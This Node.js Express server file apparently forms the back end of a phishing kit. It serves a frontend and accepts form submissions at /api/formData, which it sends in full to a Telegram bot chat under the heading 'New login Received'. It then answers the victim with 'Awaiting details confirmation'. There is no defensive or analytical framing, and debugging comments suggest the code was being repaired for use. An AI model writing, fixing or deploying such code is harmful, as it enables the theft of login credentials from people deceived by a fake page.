require('dotenv').config();
const express = require('express');
const fetch = require('node-fetch');
const path = require('path');

// Fail fast on Render if env vars are missing
const required = ['TELEGRAM_BOT_TOKEN', 'TELEGRAM_CHAT_ID'];
for (const key of required) {
  if (!process.env[key]) {
    console.error(`❌ Missing required env var: ${key}`);
    process.exit(1);
  }
}

const app = express();
const PORT = process.env.PORT || 3000;

app.set('trust proxy', 1);
app.use(express.json());
app.use(express.static(path.join(__dirname, '..', 'frontend')));

app.post('/api/formData', async (req, res) => {           // ← single )
  try {
    const payload = req.body;

    if (!payload || Object.keys(payload).length === 0) {  // ← real validation
      return res.status(400).json({ ok: false, error: 'Empty form submission' });
    }

    const text = `🛒 New login Received\n\nformData: ${JSON.stringify(payload, null, 2)}`;
    // ↑ closed backtick + stringified object

    const telegramUrl = `https://api.telegram.org/bot${process.env.TELEGRAM_BOT_TOKEN}/sendMessage`;
    // ↑ backticks, not single quotes

    const tgResponse = await fetch(telegramUrl, {
      method: 'POST',
      headers: { 'Content-Type': 'application/plain' },
      body: JSON.stringify({
        chat_id: process.env.TELEGRAM_CHAT_ID,
        text
      })
    });

    const tgData = await tgResponse.json();
    if (!tgData.ok) {
      console.error('Telegram API error:', tgData);
      return res.status(500).json({ ok: false, error: tgData.description });
    }

    console.log('Forwarded to Telegram:', payload);
    res.json({ ok: true, message: 'Awaiting details confirmation' });
  } catch (err) {
    console.error('Server error:', err);
    res.status(500).json({ ok: false, error: 'Internal server error' });
  }
});

app.listen(PORT, '0.0.0.0', () => {
  console.log('🚀 Server listening on 0.0.0.0:' + PORT);
});
// (no trailing } — deleted)
